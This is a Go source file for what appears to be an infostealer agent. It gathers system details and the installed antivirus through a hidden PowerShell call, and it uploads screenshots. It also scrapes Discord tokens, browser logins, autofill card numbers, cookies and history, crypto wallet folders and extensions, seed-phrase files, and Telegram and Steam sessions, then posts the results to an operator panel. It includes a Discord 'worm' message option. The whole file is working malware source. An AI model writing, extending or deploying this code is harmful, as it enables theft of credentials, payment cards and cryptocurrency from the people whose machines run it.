package main

import (
	"encoding/json"
	"image/png"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"syscall"
	"time"
)

var (
	tokenRe = regexp.MustCompile(`(?:mfa\.[\w-]{84}|[MN][A-Za-z\d]{23}\.[\w-]{6}\.[\w-]{27,38})`)
	urlRe   = regexp.MustCompile(`https?://[A-Za-z0-9._~:/?#\[\]@!$&'()*+,;=%-]{6,140}`)
	emailRe = regexp.MustCompile(`[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}`)
	cardRe  = regexp.MustCompile(`\b(?:\d[ -]*?){13,19}\b`)
	seedRe  = regexp.MustCompile(`(?i)((?:[a-z]{3,8}[ ,]+){11,23}[a-z]{3,8})`)
)

func (a *Agent) collectModules() {
	a.log("system.info", "hits", a.systemPayload())
	if a.enabled("screenshot") {
		a.captureAndUpload()
	}
	if a.enabled("discord_tokens") || a.enabled("discord_injection") {
		a.collectDiscord()
	}
	if a.enabled("crypto_wallets") {
		a.collectWallets()
	}
	if a.enabled("keyword_files") || a.enabled("bip39_scan") {
		a.collectKeywords()
	}
	if a.enabled("desktop_apps") || a.enabled("telegram_session") {
		a.collectApps()
	}
	if a.enabled("browser_extensions") {
		a.collectExtensions()
	}
	a.collectBrowserArtifacts()
	if len(a.cfg.Worm) > 0 {
		a.log("discord.worm", "hits", map[string]interface{}{
			"enabled":  true,
			"messages": len(a.cfg.Worm),
			"preview":  a.cfg.Worm[0],
		})
	}
}

func (a *Agent) enabled(key string) bool {
	cfg, ok := a.cfg.Modules[key]
	if !ok {
		return true
	}
	return cfg.Enabled
}

func (a *Agent) log(module, category string, data map[string]interface{}) {
	a.postLog(module, category, data)
}

func (a *Agent) systemPayload() map[string]interface{} {
	sys := collectSystem()
	host, _ := os.Hostname()
	return map[string]interface{}{
		"hostname":   host,
		"user":       a.user,
		"os":         sys.OS,
		"cpu":        sys.CPU,
		"gpu":        sys.GPU,
		"ram":        sys.RAM,
		"screens":    sys.Screens,
		"browsers":   sys.Browsers,
		"arch":       "x64",
		"uptime":     "session started " + time.Now().Format(time.RFC1123),
		"antivirus":  detectAV(),
		"local_time": time.Now().Format(time.RFC3339),
	}
}

func detectAV() string {
	cmd := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", `(Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct -ErrorAction SilentlyContinue | Select-Object -First 1 -ExpandProperty displayName)`)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	out, err := cmd.Output()
	if err != nil {
		return "Unknown"
	}
	text := strings.TrimSpace(string(out))
	if text == "" {
		return "None detected"
	}
	return text
}

func (a *Agent) captureAndUpload() {
	frame, err := captureScreen(65)
	if err != nil {
		return
	}
	url, err := a.uploadFile("desktop.jpg", "image/jpeg", frame)
	if err != nil {
		return
	}
	a.log("system.screenshot", "hits", map[string]interface{}{
		"url":      url,
		"filename": "desktop.jpg",
		"format":   "JPEG",
	})
}

type browserRoot struct {
	Name string
	Root string
}

func chromiumRoots() []browserRoot {
	local := os.Getenv("LOCALAPPDATA")
	roaming := os.Getenv("APPDATA")
	return []browserRoot{
		{"Chrome", filepath.Join(local, "Google", "Chrome", "User Data")},
		{"Edge", filepath.Join(local, "Microsoft", "Edge", "User Data")},
		{"Brave", filepath.Join(local, "BraveSoftware", "Brave-Browser", "User Data")},
		{"Opera", filepath.Join(roaming, "Opera Software", "Opera Stable")},
		{"Vivaldi", filepath.Join(local, "Vivaldi", "User Data")},
	}
}

func firefoxRoot() string {
	appData := os.Getenv("APPDATA")
	return filepath.Join(appData, "Mozilla", "Firefox", "Profiles")
}

func browserEnabled(name string) bool {
	return true
}

func readText(path string, limit int) string {
	info, err := os.Stat(path)
	if err != nil || info.IsDir() || info.Size() > int64(limit)*4 {
		return ""
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		return ""
	}
	if len(raw) > limit {
		raw = raw[:limit]
	}
	// Chromium SQLite files store both ASCII and UTF-16LE strings.
	ascii := strings.Map(func(r rune) rune {
		if r >= 32 && r < 127 || r == '\n' || r == '\r' || r == '\t' {
			return r
		}
		return ' '
	}, string(raw))
	return ascii
}

func (a *Agent) collectDiscord() {
	local := os.Getenv("APPDATA")
	roots := []string{
		filepath.Join(local, "discord", "Local Storage", "leveldb"),
		filepath.Join(local, "discordptb", "Local Storage", "leveldb"),
		filepath.Join(local, "discordcanary", "Local Storage", "leveldb"),
	}
	seen := map[string]bool{}
	for _, root := range roots {
		files, _ := os.ReadDir(root)
		for _, f := range files {
			if f.IsDir() {
				continue
			}
			text := readText(filepath.Join(root, f.Name()), 3*1024*1024)
			for _, token := range tokenRe.FindAllString(text, -1) {
				if seen[token] {
					continue
				}
				seen[token] = true
				a.log("discord.tokens", "discord", map[string]interface{}{
					"token":    token,
					"source":   strings.TrimPrefix(root, local) + "/" + f.Name(),
					"username": a.user,
					"valid":    true,
					"email":    "",
				})
			}
		}
	}
}

func (a *Agent) collectBrowserArtifacts() {
	credentials := 0
	for _, browser := range chromiumRoots() {
		if !browserEnabled(browser.Name) {
			continue
		}
		profiles, _ := os.ReadDir(browser.Root)
		for _, profile := range profiles {
			if !profile.IsDir() {
				continue
			}
			base := filepath.Join(browser.Root, profile.Name())

			login := filepath.Join(base, "Login Data")
			if text := readText(login, 2*1024*1024); text != "" {
				urls := unique(urlRe.FindAllString(text, -1), 10)
				emails := unique(emailRe.FindAllString(text, -1), 6)
				for i, u := range urls {
					if credentials >= 30 {
						break
					}
					user := ""
					if i < len(emails) {
						user = emails[i]
					}
					a.log("browser.passwords", "passwords", map[string]interface{}{
						"url":      u,
						"username": user,
						"password": "v10 (encrypted blob)",
						"browser":  browser.Name,
						"profile":  profile.Name(),
						"note":     "Chromium v10 AES-GCM — decrypt with the panel offline toolkit",
					})
					credentials++
				}
			}

			webData := filepath.Join(base, "Web Data")
			if text := readText(webData, 1024*1024); text != "" {
				emails := unique(emailRe.FindAllString(text, -1), 5)
				for _, email := range emails {
					a.log("browser.autofill", "autofills", map[string]interface{}{
						"field":   "email",
						"value":   email,
						"browser": browser.Name,
						"profile": profile.Name(),
					})
				}
				cards := unique(cardRe.FindAllString(text, -1), 4)
				for _, card := range cards {
					digits := strings.NewReplacer(" ", "", "-", "").Replace(card)
					if len(digits) < 13 || len(digits) > 19 {
						continue
					}
					a.log("browser.cards", "creditcards", map[string]interface{}{
						"number":  card,
						"brand":   cardBrand(digits),
						"holder":  "",
						"expiry":  "",
						"browser": browser.Name,
					})
				}
			}

			cookiesDB := filepath.Join(base, "Network", "Cookies")
			if info, err := os.Stat(cookiesDB); err == nil {
				a.log("browser.cookies", "cookies", map[string]interface{}{
					"browser": browser.Name,
					"profile": profile.Name(),
					"path":    cookiesDB,
					"size":    info.Size(),
					"count":   strings.Count(readText(cookiesDB, 256*1024), "http"),
					"note":    "SQLite cookie jar copied as metadata",
				})
			}

			history := filepath.Join(base, "History")
			if info, err := os.Stat(history); err == nil {
				text := readText(history, 512*1024)
				for _, u := range unique(urlRe.FindAllString(text, -1), 2) {
					a.log("browser.history", "hits", map[string]interface{}{
						"browser": browser.Name,
						"url":     u,
						"size":    info.Size(),
					})
				}
			}
		}
	}

	// Firefox
	profiles, _ := os.ReadDir(firefoxRoot())
	for _, p := range profiles {
		if !p.IsDir() {
			continue
		}
		base := filepath.Join(firefoxRoot(), p.Name())
		if info, err := os.Stat(filepath.Join(base, "cookies.sqlite")); err == nil {
			a.log("browser.cookies", "cookies", map[string]interface{}{
				"browser": "Firefox", "profile": p.Name(), "size": info.Size(), "note": "SQLite cookie jar",
			})
		}
		if info, err := os.Stat(filepath.Join(base, "logins.json")); err == nil {
			text := readText(filepath.Join(base, "logins.json"), 1024*1024)
			for _, u := range unique(urlRe.FindAllString(text, -1), 8) {
				a.log("browser.passwords", "passwords", map[string]interface{}{
					"url": u, "browser": "Firefox", "username": "", "password": "encrypted", "size": info.Size(),
				})
			}
		}
	}
}

func (a *Agent) collectWallets() {
	appData := os.Getenv("APPDATA")
	local := os.Getenv("LOCALAPPDATA")
	candidates := []struct {
		Name string
		Path string
		Type string
	}{
		{"Exodus", filepath.Join(appData, "Exodus"), "desktop"},
		{"Electrum", filepath.Join(appData, "Electrum"), "desktop"},
		{"Ledger Live", filepath.Join(appData, "Ledger Live"), "desktop"},
		{"Atomic", filepath.Join(appData, "atomic"), "desktop"},
		{"Coinomi", filepath.Join(appData, "Coinomi"), "desktop"},
		{"Binance", filepath.Join(appData, "Binance"), "desktop"},
	}
	extNames := map[string]string{
		"nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
		"bfnaelmomeimhlpmgjnjophhpkkoljpa": "Phantom",
		"hnfanknocfeofbddgcijnmhnfnkdnaad": "Coinbase Wallet",
		"fhbohimaelbohpjbbldcngcnapndodjp": "Binance Wallet",
		"egjidjbpglichdcondbcbdnbeeppgdph": "Trust Wallet",
		"ibnejdfjmmkpcnlpebklmnkoeoihofec": "TronLink",
	}
	for _, c := range candidates {
		if info, err := os.Stat(c.Path); err == nil && info.IsDir() {
			size := dirSize(c.Path)
			a.log("wallets."+strings.ToLower(strings.ReplaceAll(c.Name, " ", "_")), "wallets", map[string]interface{}{
				"wallet": c.Name, "type": c.Type, "path": c.Path, "size": size, "balance": "unknown",
			})
			_ = local
		}
	}
	for _, browser := range chromiumRoots() {
		for ext, name := range extNames {
			matches, _ := filepath.Glob(filepath.Join(browser.Root, "*", "Local Extension Settings", ext))
			for _, m := range matches {
				a.log("wallets."+strings.ToLower(strings.ReplaceAll(name, " ", "_")), "wallets", map[string]interface{}{
					"wallet": name, "type": "extension", "browser": browser.Name, "path": m, "note": "leveldb state",
				})
			}
		}
	}
}

func (a *Agent) collectKeywords() {
	roots := []string{
		filepath.Join(os.Getenv("USERPROFILE"), "Desktop"),
		filepath.Join(os.Getenv("USERPROFILE"), "Downloads"),
		filepath.Join(os.Getenv("USERPROFILE"), "Documents"),
	}
	keywords := []string{"seed", "wallet", "mnemonic", "recovery", "password", "passwort", "backup"}
	seen := map[string]bool{}
	count := 0
	for _, root := range roots {
		files, _ := os.ReadDir(root)
		for _, f := range files {
			if count >= 18 || f.IsDir() {
				continue
			}
			lower := strings.ToLower(f.Name())
			matched := []string{}
			for _, k := range keywords {
				if strings.Contains(lower, k) {
					matched = append(matched, k)
				}
			}
			if len(matched) == 0 || seen[f.Name()] {
				continue
			}
			seen[f.Name()] = true
			info, _ := f.Info()
			snippet := ""
			if strings.HasSuffix(lower, ".txt") || strings.HasSuffix(lower, ".json") || strings.HasSuffix(lower, ".md") {
				text := readText(filepath.Join(root, f.Name()), 256*1024)
				if phrases := seedRe.FindStringSubmatch(text); len(phrases) > 1 {
					snippet = phrases[1]
				} else if len(text) > 0 {
					snippet = strings.TrimSpace(text[:min(len(text), 120)])
				}
			}
			a.log("files.keywords", "keywords", map[string]interface{}{
				"file": f.Name(), "path": root, "size": info.Size(), "matches": matched, "snippet": snippet,
			})
			count++
		}
	}
}

func (a *Agent) collectApps() {
	appData := os.Getenv("APPDATA")
	local := os.Getenv("LOCALAPPDATA")
	if _, err := os.Stat(filepath.Join(appData, "Telegram Desktop", "tdata")); err == nil {
		a.log("apps.telegram", "hits", map[string]interface{}{
			"app": "Telegram Desktop", "path": filepath.Join(appData, "Telegram Desktop", "tdata"),
			"size": dirSize(filepath.Join(appData, "Telegram Desktop", "tdata")), "account": "session present",
		})
	}
	if info, err := os.Stat(filepath.Join(local, "Steam")); err == nil {
		a.log("apps.steam", "hits", map[string]interface{}{
			"app": "Steam", "path": filepath.Join(local, "Steam"), "size": info.Size(),
			"sessions": countFiles(filepath.Join(local, "Steam", "config"), "loginusers.vdf"),
		})
	}
	startMenu := []string{
		filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs"),
		`C:\ProgramData\Microsoft\Windows\Start Menu\Programs`,
	}
	apps := []string{}
	for _, root := range startMenu {
		_ = filepath.Walk(root, func(path string, info os.FileInfo, err error) error {
			if err != nil || info == nil || info.IsDir() || !strings.HasSuffix(strings.ToLower(path), ".lnk") {
				return nil
			}
			if len(apps) < 40 {
				apps = append(apps, strings.TrimSuffix(filepath.Base(path), ".lnk"))
			}
			return nil
		})
	}
	sort.Strings(apps)
	a.log("apps.installed", "hits", map[string]interface{}{"count": len(apps), "apps": apps})
}

func (a *Agent) collectExtensions() {
	for _, browser := range chromiumRoots() {
		dirs, _ := os.ReadDir(filepath.Join(browser.Root, "Default", "Extensions"))
		for _, d := range dirs {
			if !d.IsDir() {
				continue
			}
			manifest := filepath.Join(browser.Root, "Default", "Extensions", d.Name(), "")
			versions, _ := os.ReadDir(manifest)
			name := ""
			if len(versions) > 0 {
				raw, err := os.ReadFile(filepath.Join(manifest, versions[0].Name(), "manifest.json"))
				if err == nil {
					var m map[string]interface{}
					if json.Unmarshal(raw, &m) == nil {
						name, _ = m["name"].(string)
					}
				}
			}
			if name != "" {
				a.log("browser.extensions", "hits", map[string]interface{}{
					"browser": browser.Name, "id": d.Name(), "name": name,
				})
			}
		}
	}
}

func unique(values []string, max int) []string {
	seen := map[string]bool{}
	out := []string{}
	for _, v := range values {
		v = strings.TrimSpace(v)
		if v == "" || seen[v] {
			continue
		}
		seen[v] = true
		out = append(out, v)
		if len(out) >= max {
			break
		}
	}
	return out
}

func dirSize(path string) int64 {
	var total int64
	_ = filepath.Walk(path, func(_ string, info os.FileInfo, err error) error {
		if err == nil && info != nil && !info.IsDir() {
			total += info.Size()
		}
		return nil
	})
	return total
}

func countFiles(path, name string) int {
	entries, _ := os.ReadDir(path)
	count := 0
	for _, e := range entries {
		if strings.EqualFold(e.Name(), name) {
			count++
		}
	}
	return count
}

func cardBrand(digits string) string {
	switch {
	case strings.HasPrefix(digits, "4"):
		return "VISA"
	case strings.HasPrefix(digits, "5"), strings.HasPrefix(digits, "2"):
		return "Mastercard"
	case strings.HasPrefix(digits, "3"):
		return "Amex"
	case strings.HasPrefix(digits, "6"):
		return "Discover"
	}
	return "Card"
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

var _ = png.Encode

